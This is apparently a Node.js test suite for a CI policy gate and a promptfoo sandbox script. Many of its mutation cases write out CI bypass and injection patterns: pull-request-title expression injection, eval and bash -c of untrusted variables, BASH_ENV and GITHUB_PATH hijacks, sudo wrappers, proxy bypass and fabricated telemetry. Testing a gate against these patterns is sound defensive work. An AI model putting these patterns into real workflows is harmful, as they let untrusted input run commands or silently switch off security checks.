    ["B3 github['event']", mutate(text, '        run: npm test\n', "        env:\n          T: ${{ github['event'].pull_request.title }}\n        run: npm test\n"), /github\.event \/ head_ref/],
    ['B3 GITHUB.EVENT upper case', mutate(text, '        run: npm test\n', '        env:\n          T: ${{ GITHUB.EVENT.pull_request.title }}\n        run: npm test\n'), /github\.event \/ head_ref/],
    ['B3 github.event in with:', mutate(text, "          node-version: '24'\n", "          node-version: ${{ github.event.pull_request.title }}\n"), /step with/],
    ['B3 $(echo eval) "$X"', stepRun('$(echo eval) "$X"'), /expansion/],
    ['B3 bash -ec "$X"', stepRun('bash -ec "$X"'), /shell word/],
    ['B3 bash <<< "$X"', stepRun('bash <<< "$X"'), /shell word/],
    ['B3 ${E:-eval} "$X"', stepRun('${E:-eval} "$X"'), /expansion/],
    ['B3 `echo eval` "$X"', stepRun('`echo eval` "$X"'), /expansion/],
    ['B3 ${E[0]} "$X"', stepRun('${E[0]} "$X"'), /expansion/],
    ['B3 bash -e -c', stepRun('bash -e -c "$X"'), /shell word/],
    ['B3 bash --norc -c', stepRun('bash --norc -c "$X"'), /shell word/],
    ['B3 sh -xc', stepRun('sh -xc "$X"'), /shell word/],
    ['B3 bash < <(printf)', stepRun('bash < <(printf "%s" "$X")'), /shell word|hides commands/],
    ['B3 bash /dev/stdin <<<', stepRun('bash /dev/stdin <<<"$X"'), /shell word/],
    ['B3 | /usr/bin/env bash', stepRun('printf "%s" "$X" | /usr/bin/env bash'), /shell word|hides commands/],
    ['B3 bash <<EOF with $X body', stepRun('bash <<EOF\n$X\nEOF'), /shell word/],
    ['B3 env bash script', stepRun('env bash scripts/smoke-install-ts.sh'), /shell word/],
    ['B3 /bin/bash script', stepRun('/bin/bash scripts/smoke-install-ts.sh'), /shell word/],
    ['B3 bash of an uncommitted script', stepRun('bash scripts/not-committed.sh'), /shell word/],
    ['B3 x=$(eval foo)', stepRun('x=$(eval foo)'), /eval/],
    ['B3 "$RUNNER_TEMP/$X" command', stepRun('"$RUNNER_TEMP/$X" --version'), /expansion/],
    ['B3 "${RUNNER_TEMP}x/$(id)" command', stepRun('"${RUNNER_TEMP}x/$(id)" --version'), /expansion/],
    ['B3 "$X/bin/python" command', stepRun('"$X/bin/python" -m pytest'), /expansion/],
    ['B3 $\'...\' anywhere', stepRun("echo $'a'"), /ANSI-C string/],
    // ---- round 1 addendum: switching a step or job off without touching its run:
    ...Object.keys(jobs).flatMap((jn) => [
      [`S if: false (${jn})`, editStep(jn, (st) => { st.if = false; }), /step if: other than exactly always\(\)/],
      [`S if: \${{ false }} (${jn})`, editStep(jn, (st) => { st.if = '${{ false }}'; }), /step if: other than exactly always\(\)/],
      [`S if: github.event_name == 'never' (${jn})`, editStep(jn, (st) => { st.if = "github.event_name == 'never'"; }), /step if: other than exactly always\(\)/],
      [`S if: success() && false (${jn})`, editStep(jn, (st) => { st.if = 'success() && false'; }), /step if: other than exactly always\(\)/],
      [`S continue-on-error (${jn})`, editStep(jn, (st) => { st['continue-on-error'] = true; }), /continue-on-error is allowed only/],
      [`S continue-on-error expression (${jn})`, editStep(jn, (st) => { st['continue-on-error'] = '${{ true }}'; }), /continue-on-error is allowed only/],
      [`S timeout-minutes 0 (${jn})`, editStep(jn, (st) => { st['timeout-minutes'] = 0; }), /step timeout-minutes/],
      [`J if: false (${jn})`, editJob(jn, (j) => { j.if = false; }), /job-level if:/],
      [`J if: always() (${jn})`, editJob(jn, (j) => { j.if = 'always()'; }), /job-level if:/],
      [`J continue-on-error (${jn})`, editJob(jn, (j) => { j['continue-on-error'] = true; }), /job-level continue-on-error/],
      [`J timeout-minutes 0 (${jn})`, editJob(jn, (j) => { j['timeout-minutes'] = 0; }), /job timeout-minutes/],
    ]),
    // ---- round 2 review: neighbour steps and wrappers (policy rules; every one also fails the surface pin)
    ['R2 BASH_ENV via GITHUB_ENV', stepRun('echo "BASH_ENV=$RUNNER_TEMP/x.sh" >> "$GITHUB_ENV"'), /write to GITHUB_ENV/],
    ['R2 BASH_ENV in job env', editJob('python', (j) => { j.env = { BASH_ENV: '/x.sh' }; }), /env BASH_ENV is not allowed/],
    ['R2 BASH_ENV assigned in a script', stepRun('export BASH_ENV="$RUNNER_TEMP/x.sh"'), /assignment to a RUNNER_/],
    ['R2 set +o pipefail', stepRun('set +o pipefail'), /set in a run script/],
    ['R2 shopt -u -o pipefail', stepRun('shopt -u -o pipefail'), /shopt in a run script/],
    ['R2 set +o errexit', stepRun('set +o errexit'), /set in a run script/],
    ['R2 set +eu', stepRun('set +eu'), /set in a run script/],
    ['R2 advisory step name reused + continue-on-error', editJob('typescript', (j) => { const st = j.steps.find((x) => x.run === 'npm test'); st.name = ADVISORY_STEP; st['continue-on-error'] = true; }), /continue-on-error is allowed only/],
    ['R2 false && continuation before npm audit', mutate(text, '        run: npm audit --audit-level=high\n', '        run: |\n          false && \\\n            npm audit --audit-level=high\n'), /surface differs from ts\/test\/ci-surface\.json at jobs\.advisories/],
    ['R2 fabricated telemetry after tee', mutate(text, '          node scripts/run-parity.mjs | tee "$RUNNER_TEMP/parity/parity-output.txt"\n', '          node scripts/run-parity.mjs | tee "$RUNNER_TEMP/parity/parity-output.txt"\n          echo \'{"sidecar":{"latencies_ms":[1]}}\' > "$RUNNER_TEMP/parity/parity-output.txt"\n'), /surface differs from ts\/test\/ci-surface\.json at jobs\.parity/],
    ['R2 docker client config noProxy', stepRun('mkdir -p "$HOME/.docker"\necho \'{"proxies":{"default":{"noProxy":"*"}}}\' > "$HOME/.docker/config.json"'), /surface differs from ts\/test\/ci-surface\.json/],
    ['R2 DOCKER_CONFIG in job env', editJob('offline-eval', (j) => { j.env.DOCKER_CONFIG = '/x'; }), /env DOCKER_CONFIG is not allowed/],
    ['R2 fake docker via GITHUB_PATH', stepRun('echo "$RUNNER_TEMP/fake" >> "$GITHUB_PATH"'), /write to GITHUB_ENV \/ GITHUB_PATH/],
    ['R2 timeout bash -ec', stepRun('timeout 60 bash -ec "$X"'), /command wrapper timeout/],
    ['R2 setsid bash', stepRun('setsid bash -ec "$X"'), /command wrapper setsid/],
    ['R2 sudo -E bash', stepRun('sudo -E bash -ec "$X"'), /command wrapper sudo/],
    ['R2 exec -a', stepRun('exec -a x bash -ec "$X"'), /command wrapper exec/],
    ['R2 env -S', stepRun("env -S 'bash -ec' \"$X\""), /command wrapper env/],
    ['R2 script -qec', stepRun('script -qec "$X" /dev/null'), /command wrapper script/],
    ['R2 brace-expanded shell', stepRun('{/bin/bash,-ec} "$X"'), /glob, brace/],
    ['R2 globbed shell', stepRun('/bin/ba[s]h -ec "$X"'), /glob, brace/],
    ['R2 file written to RUNNER_TEMP then run', stepRun('printf "echo hi" > "$RUNNER_TEMP/run"\nchmod +x "$RUNNER_TEMP/run"\n"$RUNNER_TEMP/run"'), /expansion/],
    ['R2 RUNNER_TEMP with ..', stepRun('"$RUNNER_TEMP/../../../usr/bin/perl" -e 1'), /expansion|glob, brace/],
    ['R2 RUNNER_TEMP reassigned', stepRun('RUNNER_TEMP=/usr\n"$RUNNER_TEMP/bin/trivy" --version'), /assignment to a RUNNER_/],
    ['R2 tool outside the RUNNER_TEMP table', stepRun('"$RUNNER_TEMP/bin/other" --version'), /expansion/],
    ['R2 committed script overwritten before use', mutate(text, '        run: bash scripts/smoke-install-ts.sh\n', '        run: |\n          echo "exit 0" > scripts/smoke-install-ts.sh\n          bash scripts/smoke-install-ts.sh\n'), /surface differs from ts\/test\/ci-surface\.json at jobs\.typescript/],
    ['R2 event payload to a script and run', stepRun('jq -r .pull_request.title "$GITHUB_EVENT_PATH" > ./run\nchmod +x ./run\n./run'), /GITHUB_EVENT_PATH/],
    ['R2 ./run relative executable', stepRun('./run'), /relative executable/],
    ['R2 toJSON(github) in env', mutate(text, '        run: npm test\n', '        env:\n          T: ${{ toJSON(github) }}\n        run: npm test\n'), /bare github context/],
    // ---- m-3 / m-6 / m-7
    ['m3 exit 0 wait line moved to another step', mutate(text, '        run: npm test\n', '        run: |\n          curl -fsS -m 2 "$INGUARD_SIDECAR_URL/healthz" 2>/dev/null | grep "\\"model_sha256\\":\\"$INGUARD_MODEL_SHA256\\"" >/dev/null && exit 0\n          npm test\n'), /exit without a non-zero/],
    ['m6 CR in a run script', mutate(text, '        run: npm test\n', '        run: "npm test\\r"\n'), /raw CR/],
    ['m6 NBSP in a run script', mutate(text, '        run: npm test\n', `        run: "npm test${String.fromCharCode(160)}"\n`), /invisible character/],
    ...Object.keys(jobs).map((jn) => [`m7 exit $((0)) first in the first run step of ${jn}`, firstRunStep(jn, 'exit $((0))\n'), /exit without a non-zero/]),
  ];
  const seen = new Set();
  for (const [name, mutated, re] of mutants) {
    assert.ok(!seen.has(name), `duplicate mutant name ${name}`);
    seen.add(name);
    YAML.parse(mutated); // a YAML error must not count as the mutant failing
    assert.ok(surfaceProblems(mutated).length > 0, `mutant must also fail the surface pin: ${name}`);
    // each mutant must fail through its own policy rule; only the deliberately surface-only ones may match the surface message
    const problems = re.source.includes('surface differs') ? [...gateProblems(mutated), ...surfaceProblems(mutated)] : gateProblems(mutated);
    assert.ok(problems.length > 0, `mutant must fail the suite: ${name}`);
    assert.match(problems.join('\n'), re, `mutant ${name} must fail for its intended reason; got: ${problems.join(' || ').slice(0, 600)}`);
  }
  assert.ok(mutants.length >= 35);
});

test('Task 002-26 mutants of Q-9 (in memory, eval/pf-sandbox.sh): each fails the structure; the behaviour run fails the Q-9 ones by itself', () => {
  const PXLINE = 'export http_proxy="$HTTP_PROXY" https_proxy="$HTTPS_PROXY"\n';
  const NPLINE = "export NO_PROXY='' no_proxy=''\n";
  const SMOKE_CMD = '"$PF" eval -c eval/promptfooconfig.yaml --no-cache -o "$INGUARD_OUT/smoke.json"\n';
  const EMPTY_COND = 's.errors !== 14 || s.successes !== 1';
  const KILL = 'kill -TERM "$PROXY_PID"\n';
  const CHECK = 'node eval/deny-proxy.mjs --check-log "$INGUARD_OUT/deny.log"\n';
  const FIRST = 'set -euo pipefail\n';
  const mutants = [
    // Q-9 #3
    ['Q9-3 unset NODE_USE_ENV_PROXY', mutate(SANDBOX_SH, PXLINE, `${PXLINE}unset NODE_USE_ENV_PROXY\n`), /unset in the sandbox script/, /NODE_USE_ENV_PROXY is not 1/, []],
    ['Q9-3 export -n NODE_USE_ENV_PROXY', mutate(SANDBOX_SH, PXLINE, `${PXLINE}export -n NODE_USE_ENV_PROXY\n`), /export -n|NODE_USE_ENV_PROXY/, /NODE_USE_ENV_PROXY is not 1/, []],
    ['Q9-3 NODE_USE_ENV_PROXY=0', mutate(SANDBOX_SH, PXLINE, `${PXLINE}export NODE_USE_ENV_PROXY=0\n`), /NODE_USE_ENV_PROXY/, /NODE_USE_ENV_PROXY is not 1/, []],
    ['Q9-3 env -u NODE_USE_ENV_PROXY on the promptfoo call', mutate(SANDBOX_SH, SMOKE_CMD, `env -u NODE_USE_ENV_PROXY ${SMOKE_CMD}`), /NODE_USE_ENV_PROXY|pinned body/, /NODE_USE_ENV_PROXY is not 1/, []],
    ['Q9-3 proxy variables dropped', mutate(SANDBOX_SH, PXLINE, ''), /pinned body/, /proxy variables are not the deny proxy/, []],
    ['R2 NO_PROXY reset line removed (docker client noProxy reaches promptfoo)', mutate(SANDBOX_SH, NPLINE, ''), /pinned body/, /NO_PROXY is set/, []],
    ['R2 NO_PROXY reset to *', mutate(SANDBOX_SH, NPLINE, "export NO_PROXY='*' no_proxy='*'\n"), /pinned body/, /NO_PROXY is set/, []],
    ['Q9-3 export NO_PROXY=*', mutate(SANDBOX_SH, NPLINE, `${NPLINE}export NO_PROXY='*'\n`), /pinned body/, /NO_PROXY is set/, []],
    ['Q9-3 export no_proxy=*', mutate(SANDBOX_SH, NPLINE, `${NPLINE}export no_proxy='*'\n`), /pinned body/, /no_proxy is set/, []],
    ['m6 CR after the set line', mutate(SANDBOX_SH, FIRST, 'set -euo pipefail\r\n'), /raw CR/, null],
    ['m6 NBSP after a pinned line', mutate(SANDBOX_SH, CHECK, `${CHECK.trimEnd()}${String.fromCharCode(160)}\n`), /invisible character/, null],
    // Q-9 #4: partial neuters of the empty-fixture stats check
    ['Q9-4 errors half neutered', mutate(SANDBOX_SH, EMPTY_COND, `false && s.errors !== 14 || s.successes !== 1`), /pinned body/, /empty_errors/, ['empty_errors']],
    ['Q9-4 successes half neutered', mutate(SANDBOX_SH, EMPTY_COND, 's.errors !== 14 || false && s.successes !== 1'), /pinned body/, /empty_successes/, ['empty_successes']],
    ['Q9-4 whole condition false &&', mutate(SANDBOX_SH, `if (${EMPTY_COND})`, `if (false && (${EMPTY_COND}))`), /pinned body/, /empty_errors/, ['empty_errors']],
    ['Q9-4 errors compared to the wrong count', mutate(SANDBOX_SH, 's.errors !== 14', 's.errors !== 13'), /pinned body/, /sandbox run with a well-behaved promptfoo/, []],
    // the rest: structure only (behaviour is also asserted below for a sample)
    ['exit 0 before the smoke', mutate(SANDBOX_SH, SMOKE_CMD, `exit 0\n${SMOKE_CMD}`), /exit without a non-zero literal status/, /ok run/],
    ['false && on the smoke run', mutate(SANDBOX_SH, SMOKE_CMD, `false && ${SMOKE_CMD}`), /false in the sandbox script|conditional neuter/, /smoke|well-behaved/],
    ['smoke run || true', mutate(SANDBOX_SH, SMOKE_CMD, SMOKE_CMD.replace('\n', ' || true\n')), /swallowed failure/, null],
    ['smoke run || :', mutate(SANDBOX_SH, SMOKE_CMD, SMOKE_CMD.replace('\n', ' || :\n')), /swallowed failure/, null],
    ['set +e', mutate(SANDBOX_SH, FIRST, `${FIRST}set +e\n`), /set outside the pinned first line/, null],
    ['set -e dropped', mutate(SANDBOX_SH, 'set -euo pipefail', 'set -uo pipefail'), /pinned body/, null],
    ['if false around the kill', mutate(SANDBOX_SH, KILL, `if false; then\n${KILL}fi\n`), /if in the sandbox script/, null],
    ['function around the check-log', mutate(SANDBOX_SH, CHECK, `unused() {\n${CHECK}}\n`), /function definition/, null],
    ['exec true before the check-log', mutate(SANDBOX_SH, CHECK, `exec true\n${CHECK}`), /exec in the sandbox script/, null],
    ['return before the check-log', mutate(SANDBOX_SH, CHECK, `return 0\n${CHECK}`), /return in the sandbox script/, null],
    ['heredoc swallows the check-log', mutate(SANDBOX_SH, CHECK, `: <<'EOT'\n${CHECK}EOT\n`), /heredoc/, null],
    ['<<$\'EOT\' heredoc swallows the check-log', mutate(SANDBOX_SH, CHECK, `: <<$'EOT'\n${CHECK}EOT\n`), /heredoc|\$'/, null],
    ['continuation hides the check-log', mutate(SANDBOX_SH, CHECK, `: \\\n${CHECK}`), /backslash continuation/, null],
    ['$\'...\' string spans lines', mutate(SANDBOX_SH, CHECK, `: $'\\'\n${CHECK}\\''\\'\n`), /\$'|quote stays open|pinned body/, null],
    ['check-log only in a comment', mutate(SANDBOX_SH, CHECK, `# ${CHECK}`), /pinned body/, null],
    ['trailing comment on a pinned line', mutate(SANDBOX_SH, CHECK, `${CHECK.trimEnd()} # ok\n`), /pinned body/, null],
    ['wait swallowed', mutate(SANDBOX_SH, 'wait "$PROXY_PID" || rc=$?', 'wait "$PROXY_PID" || true'), /swallowed failure/, null],
    ['rc check weakened', mutate(SANDBOX_SH, '[ "$rc" -eq 100 ]', '[ "$rc" -ge 0 ]'), /pinned body/, /empty_rc0|empty_rc1/],
    ['kill removed', mutate(SANDBOX_SH, KILL, ''), /pinned body/, null],
    ['eval "$X"', mutate(SANDBOX_SH, FIRST, `${FIRST}eval "$X"\n`), /eval/, null],
    ['bash -c', mutate(SANDBOX_SH, FIRST, `${FIRST}bash -c 'true'\n`), /hides commands/, null],
    ['piped into sh', mutate(SANDBOX_SH, FIRST, `${FIRST}echo x | sh\n`), /hides commands/, null],
    ['source', mutate(SANDBOX_SH, FIRST, `${FIRST}source /dev/null\n`), /source/, null],
    ['${{ }} indirection', mutate(SANDBOX_SH, FIRST, `${FIRST}echo \${{ github.event.pull_request.title }}\n`), /\$\{\{/, null],
    ['variable as command', mutate(SANDBOX_SH, FIRST, `${FIRST}X=eval\n$X true\n`), /pinned body/, null],
    ['quote left open at the end', `${SANDBOX_SH}echo "\n`, /quote stays open/, null],
    ['trap on exit', mutate(SANDBOX_SH, FIRST, `${FIRST}trap 'exit 0' EXIT\n`), /trap in the sandbox script/, null],
    ['exit 0 inside the proxy-start guard', mutate(SANDBOX_SH, "echo 'deny proxy did not start' >&2; exit 1;", "echo 'deny proxy did not start' >&2; exit 0;"), /exit without a non-zero literal status/, null],
  ];
  const seen = new Set();
  for (const [name, mutated, structRe] of mutants) {
    assert.ok(!seen.has(name), `duplicate mutant name ${name}`);
    seen.add(name);
    const sp = sandboxStructureProblems(mutated);
    assert.ok(sp.length > 0, `mutant must fail the structure: ${name}`);
    assert.match(sp.join('\n'), structRe, `mutant ${name} must fail for its intended reason; got: ${sp.join(' || ').slice(0, 500)}`);
  }
  assert.ok(mutants.length >= 35);
  // The behaviour run alone (structure ignored) fails every Q-9 mutant of this file, for the stated reason.
  for (const [name, mutated, , behaviorRe, modes] of mutants.filter((m) => m[3] instanceof RegExp && /^Q9-/.test(m[0]))) {
    const bp = sandboxBehaviorProblems(mutated, modes);
    assert.ok(bp.length > 0, `behaviour run must fail the mutant on its own: ${name}`);
    assert.match(bp.join('\n'), behaviorRe, `mutant ${name} behaviour reason; got: ${bp.join(' || ').slice(0, 500)}`);
  }
});

test('Task 002-26 round 1: the planned gate 9, gate 11 and gate 8 SBOM steps (002-27b / 002-28), tools called by "$RUNNER_TEMP/bin/<tool>", stay accepted; expansions in command words stay rejected', () => {
  const H = '--require-hashes --only-binary=:all: -r';
  const CHECKOUT = 'actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1 # v7.0.1';
  const SETUP_PY = 'actions/setup-python@6d4fd22b20465ccc0f7354476588e8df7c9ca0e0 # v7.1.0';
  const UPLOAD = 'actions/upload-artifact@cf430e030ddbb5b0abf93d22962f4752f3646cd9 # v7.0.2';
  const gate9 = (extra = '') => `
  iac-scan-sample:
    name: gate 9 sample - IaC scan (checkov, trivy)
    runs-on: ubuntu-24.04
    timeout-minutes: 20
    steps:
      - uses: ${CHECKOUT}
        with:
          persist-credentials: false
      - uses: ${SETUP_PY}
        with:
          python-version: '3.12'
      - name: Install checkov from the hash lock
        run: |
          python -m venv "$RUNNER_TEMP/checkov-env"
          "$RUNNER_TEMP/checkov-env/bin/python" -m pip install ${H} scripts/requirements-pip.lock
          "$RUNNER_TEMP/checkov-env/bin/python" -m pip install ${H} ci/locks/checkov.lock
      - name: checkov
        run: |
          "$RUNNER_TEMP/checkov-env/bin/checkov" -f docker/sidecar.Dockerfile -f .github/workflows/ci.yml --framework dockerfile github_actions --skip-download --compact --quiet
      - name: Install cosign and trivy (verified installers)
        run: |
          bash scripts/install-cosign.sh "$RUNNER_TEMP/bin"
          bash scripts/install-trivy.sh "$RUNNER_TEMP/bin"
      - name: trivy config
        run: |
          "$RUNNER_TEMP/bin/trivy" config --exit-code 1 --severity HIGH,CRITICAL --skip-check-update --skip-version-check --ignorefile .trivyignore.yaml --quiet docker
          "$RUNNER_TEMP/bin/trivy" config --exit-code 1 --severity HIGH,CRITICAL --skip-check-update --skip-version-check --ignorefile .trivyignore.yaml --quiet .github/workflows
${extra}`;
  const gate11 = `
  sbom-npm-sample:
    name: gate 11 - npm SBOM (CycloneDX)
    runs-on: ubuntu-24.04
    timeout-minutes: 15
    steps:
      - uses: ${CHECKOUT}
        with:
          persist-credentials: false
      - run: npm ci --ignore-scripts
      - run: npm sbom --sbom-format cyclonedx --omit=dev > sbom-npm.cdx.json
      - run: jq -e '.bomFormat == "CycloneDX" and (.components | length) > 0' sbom-npm.cdx.json
      - uses: ${UPLOAD}
        with:
          name: sbom-npm
          path: sbom-npm.cdx.json
`;
  const gate8Sbom = `      - name: Sidecar image SBOM (CycloneDX, offline)
        run: |
          bash scripts/install-cosign.sh "$RUNNER_TEMP/bin"
          bash scripts/install-trivy.sh "$RUNNER_TEMP/bin"
          docker save inguard-sidecar:ci -o "$RUNNER_TEMP/sidecar.tar"
          "$RUNNER_TEMP/bin/trivy" image --input "$RUNNER_TEMP/sidecar.tar" --format cyclonedx --output sbom-sidecar-image.cdx.json --skip-version-check --skip-db-update --skip-java-db-update --scanners license --cache-dir "$RUNNER_TEMP/trivy-cache"
          jq -e '.bomFormat == "CycloneDX" and (.components | length) > 0 and ([.components[].name] | index("onnxruntime") != null)' sbom-sidecar-image.cdx.json
      - uses: ${UPLOAD}
        with:
          name: sbom-sidecar-image
          path: sbom-sidecar-image.cdx.json
`;
  const gate9Upload = `      - uses: ${UPLOAD}
        if: always()
        with:
          name: iac-scan-output
          path: sbom-sidecar-image.cdx.json
`;
  const full = `${text.trimEnd()}\n${gate8Sbom}${gate9(gate9Upload)}${gate11}`;
  assert.deepEqual(gateProblems(full), []);
  // the legitimate $RUNNER_TEMP forms already in ci.yml stay accepted
  assert.ok(text.includes('"$RUNNER_TEMP/sidecar-env/bin/python" -m pip install') && text.includes('"$RUNNER_TEMP/audit-env/bin/pip-audit"'));
  assert.deepEqual(gateProblems(text), []);
  // negatives: expansion inside the command word
  for (const bad of ['"$RUNNER_TEMP/$X/trivy" --version', '"${RUNNER_TEMP}x/$(id)" --version', '"$X/bin/python" -m pytest', '"$RUNNER_TEMP/bin/$(echo trivy)" --version', '"$RUNNER_TEMP/bin/tri vy" --version']) {
    const mutated = `${text.trimEnd()}\n${gate9(`      - name: planted\n        run: |\n          ${bad}\n`)}`;
    assert.match(gateProblems(mutated).join('\n'), /command word contains an expansion|unrecognised/, bad);
  }
});

test('Task 002-26 round 3: surface pin collapses nothing - trailing-backslash blank, .nan/.inf, list run, extra workflow files', () => {
  const doc = () => YAML.parse(text);
  // 1. trailing whitespace after a final backslash breaks the continuation in bash and must stay visible
  const cont = mutate(text, '          docker run --rm --network=none --read-only --tmpfs /tmp \\\n', '          docker run --rm --network=none --read-only --tmpfs /tmp \\ \n');
  assert.match(surfaceProblems(cont).join('\n'), /surface differs from ts\/test\/ci-surface\.json at jobs\.offline-eval/);
  // 2. non-finite numbers do not collapse into null
  for (const nf of ['.nan', '.inf', '-.inf']) {
    const m = mutate(text, '  pull_request:\n', `  pull_request: ${nf}\n`);
    assert.match(surfaceProblems(m).join('\n'), /surface differs from ts\/test\/ci-surface\.json at on\.pull_request/, nf);
  }
  // 3. a non-string run is tagged, not equal to the line array of a string run
  const d = doc();
  const st = d.jobs.typescript.steps.find((x) => x.run === 'npm test');
  st.run = ['npm test'];
  assert.match(surfaceProblems(YAML.stringify(d)).join('\n'), /surface differs from ts\/test\/ci-surface\.json at jobs\.typescript\.steps\[\d+\] "npm test/);
  const d2 = doc();
  d2.jobs.typescript.steps.find((x) => x.run === 'npm test').run = { a: 'npm test' };
  assert.match(surfaceProblems(YAML.stringify(d2)).join('\n'), /surface differs/);
  // 4. the workflows directory holds exactly ci.yml and .github only workflows
  assert.deepEqual(workflowDirProblems(fs.readdirSync(path.join(REPO, '.github', 'workflows')), fs.readdirSync(path.join(REPO, '.github'))), []);
  assert.match(workflowDirProblems(['ci.yml', 'extra.yml'], ['workflows']).join('\n'), /exactly \[ci\.yml\]/);
  assert.match(workflowDirProblems(['ci.yaml'], ['workflows']).join('\n'), /exactly \[ci\.yml\]/);
  assert.match(workflowDirProblems(['ci.yml'], ['workflows', 'dependabot.yml']).join('\n'), /only the workflows directory/);
  // a real second workflow file in a temp copy of the directory is seen by the same function
  const tmp = fs.mkdtempSync(path.join(os.tmpdir(), 'ci-wf-'));
  try {
    fs.mkdirSync(path.join(tmp, 'workflows'));
    fs.writeFileSync(path.join(tmp, 'workflows', 'ci.yml'), text);
    fs.writeFileSync(path.join(tmp, 'workflows', 'shadow.yml'), 'name: shadow\n');
    assert.match(workflowDirProblems(fs.readdirSync(path.join(tmp, 'workflows')), fs.readdirSync(tmp)).join('\n'), /exactly \[ci\.yml\]/);
  } finally {
    fs.rmSync(tmp, { recursive: true, force: true });
  }
});

test('TC-UNIT-04 (AC-11.4): the C-1 test fails on a smoke script that builds with "$PY" -m build --no-isolation', () => {
  const real = fs.readFileSync(path.join(REPO, 'scripts', 'smoke-install-py.sh'), 'utf8');
  assert.deepEqual(c1SmokeProblems(real), []);
  const BUILD = '"$BUILD_VENV/bin/python" -m build --no-isolation';
  assert.ok(real.includes(BUILD));
  const bad = mutate(real, BUILD, '"$PY" -m build --no-isolation');
  assert.match(c1SmokeProblems(bad).join('\n'), /the build must run with the venv interpreter that holds the build lock/);
  const noIso = mutate(real, BUILD, '"$BUILD_VENV/bin/python" -m build');
  assert.match(c1SmokeProblems(noIso).join('\n'), /--no-isolation/);
  const sysPy = mutate(real, BUILD, 'python3 -m build --no-isolation');
  assert.match(c1SmokeProblems(sysPy).join('\n'), /the build must run with the venv interpreter/);
  const reassigned = mutate(real, 'mkdir -p "$DIST"\n', 'mkdir -p "$DIST"\nBUILD_VENV="$(dirname "$(dirname "$PY")")"\n');
  assert.match(c1SmokeProblems(reassigned).join('\n'), /BUILD_VENV must be assigned exactly once/);
  assert.match(smokeProblems(reassigned).join('\n'), /assignment to a lock/);
  const linked = mutate(real, 'DIST="$WORK/dist"\n', 'ln -sf "$PY" "$BUILD_VENV/bin/python"\nDIST="$WORK/dist"\n');
  assert.match(c1SmokeProblems(linked).join('\n'), /onto a venv bin\/python/);
  assert.match(smokeProblems(linked).join('\n'), /onto a venv bin\/python/);
  for (const [name, mutated] of [
    ['rm -rf bin then ln -s', mutate(real, 'DIST="$WORK/dist"\n', 'rm -rf "$BUILD_VENV/bin" && ln -s "$(dirname "$PY")" "$BUILD_VENV/bin"\nDIST="$WORK/dist"\n')],
    ['cp -R python bin dir', mutate(real, 'DIST="$WORK/dist"\n', 'cp -R "$(dirname "$PY")/." "$BUILD_VENV/bin/"\nDIST="$WORK/dist"\n')],
    ['pyvenv.cfg system-site-packages', mutate(real, 'DIST="$WORK/dist"\n', `sed -i.bak 's/false/true/' "$BUILD_VENV/pyvenv.cfg"\nDIST="$WORK/dist"\n`)],
    ['venv-build named by path', mutate(real, 'DIST="$WORK/dist"\n', 'chmod +x "$WORK/venv-build/bin/python"\nDIST="$WORK/dist"\n')],
    ['symlink venv-bui\'ld\'', mutate(real, 'BUILD_VENV="$WORK/venv-build"\n', 'ln -s "$(dirname "$(dirname "$PY")")" "$WORK/venv-bui"\'ld\'\nBUILD_VENV="$WORK/venv-build"\n')],
    ['symlink venv-$(printf build)', mutate(real, 'BUILD_VENV="$WORK/venv-build"\n', 'ln -s "$(dirname "$(dirname "$PY")")" "$WORK/venv-$(printf build)"\nBUILD_VENV="$WORK/venv-build"\n')],
    ['existence guard removed', mutate(real, '[ ! -e "$BUILD_VENV" ] || fail "build venv path already exists"\n', '')],
    ['block split by a line', mutate(real, 'mkdir -p "$DIST"\n', 'mkdir -p "$DIST"\n:\n')],
  ]) {
    assert.match(c1SmokeProblems(mutated).join('\n'), /build block|names the build venv|onto a venv bin|ln in the smoke script/, `c1 ${name}`);
    assert.match(smokeProblems(mutated).join('\n'), /build block|names the build venv|onto a venv bin|ln in the smoke script/, `smoke ${name}`);
  }
  const noLock = mutate(real, '-r "$BUILD_LOCK"\nDIST', '-r "$PIP_LOCK"\nDIST');
  assert.match(c1SmokeProblems(noLock).join('\n'), /hash-locked build toolchain must precede the build|build/);
});

test('no invisible / bidi / format characters in files owned by this task', () => {
  const RAW = /[\p{Cf}\p{Zl}\p{Zp}\u180e]/u; // Cf covers soft hyphen, ZW*, bidi controls, BOM, tags
  for (const rel of ['.github/workflows/ci.yml', 'scripts/smoke-install-ts.sh', 'scripts/smoke-install-py.sh', 'scripts/check_wheel_metadata.py', 'python/tests/test_wheel_metadata.py', 'scripts/.AGENTS.md', 'README.md', 'ts/test/ci-workflow.test.mjs', 'ts/test/.AGENTS.md', 'eval/pf-sandbox.sh', 'eval/.AGENTS.md', 'ts/test/_ci-script.mjs', 'ts/test/_regen-ci-surface.mjs']) {
    const p = path.join(REPO, rel);
    if (!fs.existsSync(p)) continue;
    const m = RAW.exec(fs.readFileSync(p, 'utf8'));
    assert.ok(!m, `${rel} contains U+${m?.[0].codePointAt(0).toString(16)}`);
  }
});

for (const script of ['smoke-install-ts.sh', 'smoke-install-py.sh']) {
  test(`scripts/${script}: strict mode, trap cleanup, isolation, required checks`, () => {
    const p = path.join(REPO, 'scripts', script);
    const s = fs.readFileSync(p, 'utf8');
    assert.match(s, /^#!\/usr\/bin\/env bash/);
    assert.match(s, /^set -euo pipefail$/m);
    assert.match(s, /^trap cleanup EXIT$/m);
    assert.match(s, /mktemp -d/);
    assert.match(s, /REPO_ROOT="\$\(cd "\$\(dirname "\$\{BASH_SOURCE\[0\]\}"\)\/\.\." && pwd -P\)"/);
    assert.match(s, /verify_?[aA]sset_?[pP]ins/);
    assert.match(s, /default-v1\.yaml/);
    assert.ok(fs.statSync(p).mode & 0o111, 'script must be executable');
    const syntax = spawnSync('bash', ['-n', p], { encoding: 'utf8' });
    assert.equal(syntax.status, 0, syntax.stderr);
    if (script.endsWith('ts.sh')) {
      assert.match(s, /npm pack/);
      assert.match(s, /git\+file:\/\//);
      for (const sub of ['core', 'normalize', 'rules', 'secrets', 'fence', 'detectors', 'span', 'output', 'tool_policy', 'eval-kit']) {
        assert.ok(s.includes(`import * as`) && (s.includes(`inguard/${sub}'`) || s.includes(`/${sub}'`)), `subpath ${sub}`);
      }
      assert.match(s, /\.map/);
      assert.match(s, /inguard\/package\.json/);
      assert.match(s, /smoke\.mjs/);
      assert.match(s, /smoke\.cjs/);
      assert.match(s, /INGUARD_SMOKE_SKIP_GIT/);
      assert.ok(!/\bCI\b/.test(s.replace(/#.*$/gm, '')), 'skip decisions must not key on CI');
      assert.match(s, /TAR_LISTING="\$\(tar -tzf/);
